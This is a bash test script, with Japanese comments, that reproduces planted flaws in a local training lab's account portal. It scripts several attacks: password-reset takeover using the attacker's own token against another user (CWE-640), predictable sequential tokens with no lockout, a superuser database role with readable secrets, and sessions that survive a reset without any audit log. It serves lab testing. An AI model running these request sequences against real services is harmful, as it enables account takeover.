#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18620}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18621}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# このラボ固有のヘルス識別子でだけ ready を判定する（variant には依存しない）。
echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-account-portal-lab" and d.get("users_seeded")==5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-account-portal-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

# HTTP の相手（127.0.0.1:PORT）と docker compose exec の相手（DB）が、このディレクトリから
# 起動した同じ Compose スタックであることを確かめる（同名プロジェクトの別コピーと取り違えない）。
docker compose ps -q > "$TMP_DIR/cids"
python3 - "$TMP_DIR/cids" "$PORT" "$PWD" <<'PY2'
import json, os, subprocess, sys
cids = [c for c in open(sys.argv[1]).read().split() if c]
port, here = sys.argv[2], os.path.realpath(sys.argv[3])
if not cids:
    sys.exit("ERROR: このディレクトリの Compose スタックが起動していません（docker compose up -d --build を先に実行）")
owner = None
for cid in cids:
    info = json.loads(subprocess.check_output(["docker", "inspect", cid], text=True))[0]
    for binds in (info["NetworkSettings"]["Ports"] or {}).values():
        for b in binds or []:
            if b.get("HostPort") == port:
                owner = info
if owner is None:
    sys.exit(f"ERROR: 127.0.0.1:{port} はこのディレクトリの Compose スタックが公開しているポートではありません（別のサービスか別のコピーが使用中）")
wd = owner["Config"]["Labels"].get("com.docker.compose.project.working_dir", "")
if os.path.realpath(wd) != here:
    sys.exit(f"ERROR: 同名の Compose プロジェクトが別のディレクトリ（{wd}）から起動されています。そちらで docker compose down -v してから実行してください")
PY2

pg() {  # postgres 権限で1文を実行し、値だけを返す
  docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -q -t -A -c "$1"
}
# 攻撃者本人のメールボックス（lab_mail_outbox）に、この要求で新しく届いた確認トークンを読み取る
# ヘルパー（古い行を読まないよう、要求の直前の mail_id より後の行だけを見る）。第三者のメールボックスは読まない。
mail_mark() { pg "SELECT coalesce(max(mail_id), 0) FROM lab_mail_outbox;"; }
request_own_token() {  # request_own_token <account_ref> <own_email>
  local m body
  m="$(mail_mark)"
  body="{\"account_ref\": \"$1\"}"
  curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/request" \
    -H 'Content-Type: application/json' --data "$body" >/dev/null
  pg "SELECT coalesce((SELECT token FROM lab_mail_outbox WHERE to_email = '$2' AND mail_id > ${m} ORDER BY mail_id DESC LIMIT 1), '');"
}

ATTACKER="subject@example.invalid"   # user-subject（攻撃者自身のアカウント）
VICTIM="user-nagisa"                  # 被害者のログインID（公開情報）

echo "=== [1] reset_authz: 自分宛てトークンで他人のパスワードを変更できる（CWE-640） ==="
# 1-a. 攻撃者が自分のアカウント宛てに再設定を要求し、自分のメールボックスのトークンを得る
OWN_TOKEN="$(request_own_token "$ATTACKER" "$ATTACKER")"
if [[ -z "$OWN_TOKEN" ]]; then
  echo "FAIL: attacker's own reset token was not issued" >&2
  exit 1
fi

# 1-b. そのトークンで、別人（VICTIM）のパスワードを変更する
ATTACK_PW="attacker_set_pw_001"
confirm_code="$(curl -s -o "$TMP_DIR/confirm.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"${VICTIM}\", \"token\": \"${OWN_TOKEN}\", \"new_password\": \"${ATTACK_PW}\"}")"
if [[ "$confirm_code" != "200" ]]; then
  echo "FAIL: expected confirm to succeed with foreign token on vulnerable main, got ${confirm_code}" >&2
  cat "$TMP_DIR/confirm.json" >&2 || true
  exit 1
fi

# 1-c. 乗っ取りの確認：攻撃者が設定したパスワードで被害者としてログインできる
login_code="$(curl -s -o "$TMP_DIR/login.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/login" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"${VICTIM}\", \"password\": \"${ATTACK_PW}\"}")"
if [[ "$login_code" != "200" ]]; then
  echo "FAIL: expected takeover login to succeed on vulnerable main, got ${login_code}" >&2
  exit 1
fi
echo "REPRODUCED reset_authz: 攻撃者自身のトークンで ${VICTIM} のパスワードを変更し、ログインできた。"

echo "=== [2] brute_force: 確認トークンが推測しやすく、試行回数も制限されない ==="
# 2-a. 連番ベースのトークン（rtN 形式）。続けて2回要求すると番号が1つずつ増える＝次の値を予測できる
T1="$(request_own_token "$ATTACKER" "$ATTACKER")"
T2="$(request_own_token "$ATTACKER" "$ATTACKER")"
if ! python3 - "$T1" "$T2" <<'PY2'
import re, sys
a, b = (re.fullmatch(r"rt([0-9]+)", t) for t in sys.argv[1:3])
sys.exit(0 if a and b and int(b.group(1)) == int(a.group(1)) + 1 else 1)
PY2
then
  echo "FAIL: expected sequential predictable tokens (rtN, rtN+1) on vulnerable main, got '${T1}', '${T2}'" >&2
  exit 1
fi
# 2-b. 自分のアカウントへ誤りトークンを8回送っても、毎回 400 のまま（ロックの応答にも 5xx にもならない）
for i in $(seq 1 8); do
  wrong_body="{\"account_ref\": \"user-subject\", \"token\": \"wrong-token-${i}\", \"new_password\": \"x\"}"
  c="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
    -H 'Content-Type: application/json' --data "$wrong_body" || true)"
  if [[ "$c" != "400" ]]; then
    echo "FAIL: expected wrong token #${i} to be rejected with plain 400 (no lockout) on vulnerable main, got ${c}" >&2
    exit 1
  fi
done
# 2-c. 8回失敗した後でも、正しいトークン（最新の T2）で再設定できる＝ロックされていない
own_body="{\"account_ref\": \"user-subject\", \"token\": \"${T2}\", \"new_password\": \"own_pw_after_8_failures\"}"
c="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' --data "$own_body" || true)"
login_body='{"account_ref": "user-subject", "password": "own_pw_after_8_failures"}'
lc="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/login" \
  -H 'Content-Type: application/json' --data "$login_body" || true)"
if [[ "$c" != "200" || "$lc" != "200" ]]; then
  echo "FAIL: expected the correct token to still work after 8 wrong tokens on vulnerable main (confirm=${c}, login=${lc})" >&2
  exit 1
fi
echo "REPRODUCED brute_force: トークンは ${T1} → ${T2} の連番で推測しやすく、誤り8回の後も正しいトークンで再設定できる（ロックなし）。"

echo "=== [3] infra_priv: 直通ポート・DBスーパーユーザー・内部秘密表の参照 ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-account-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve the lab on vulnerable main" >&2
  exit 1
fi
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; conn=psycopg.connect(os.environ["DATABASE_URL"]); print(conn.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected portal_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
secret_read="$(docker compose exec -T api python3 -c 'import os,psycopg; conn=psycopg.connect(os.environ["DATABASE_URL"]); print(conn.execute("SELECT count(*) FROM system_admin_secrets").fetchone()[0])')"
if [[ "$secret_read" != "1" ]]; then
  echo "FAIL: expected portal_app to read system_admin_secrets on vulnerable main, got ${secret_read}" >&2
  exit 1
fi
echo "REPRODUCED infra_priv: 直通ポート ${DIRECT_PORT} が開き、DBロールは SUPERUSER、秘密表も参照可能。"

echo "=== [4] session_audit: 再設定後も既存セッションが有効・監査記録なし ==="
pre_logs="$(pg "SELECT count(*) FROM reset_audit_logs;")"
# 4-a. 正規フローで user-mimori のパスワードを設定してログイン（セッションを得る）
MTOKEN="$(request_own_token user-mimori 'mimori@example.invalid')"
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"user-mimori\", \"token\": \"${MTOKEN}\", \"new_password\": \"known_pw_001\"}" >/dev/null
SESS="$(curl -fsS -m 5 -X POST "${BASE_URL}/api/login" \
  -H 'Content-Type: application/json' \
  --data '{"account_ref": "user-mimori", "password": "known_pw_001"}' | python3 -c 'import sys,json; print(json.load(sys.stdin)["session_token"])')"
# 4-b. もう一度パスワードを再設定する
MTOKEN2="$(request_own_token user-mimori 'mimori@example.invalid')"
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"user-mimori\", \"token\": \"${MTOKEN2}\", \"new_password\": \"known_pw_002\"}" >/dev/null
# 4-c. 再設定後も古いセッションがそのまま使える
acct_code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -H "Authorization: Bearer ${SESS}" "${BASE_URL}/api/account")"
if [[ "$acct_code" != "200" ]]; then
  echo "FAIL: expected old session to remain valid after reset on vulnerable main, got ${acct_code}" >&2
  exit 1
fi
post_logs="$(pg "SELECT count(*) FROM reset_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED session_audit: 再設定後も古いセッションが有効で、監査記録は増えていない（0件）。"

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
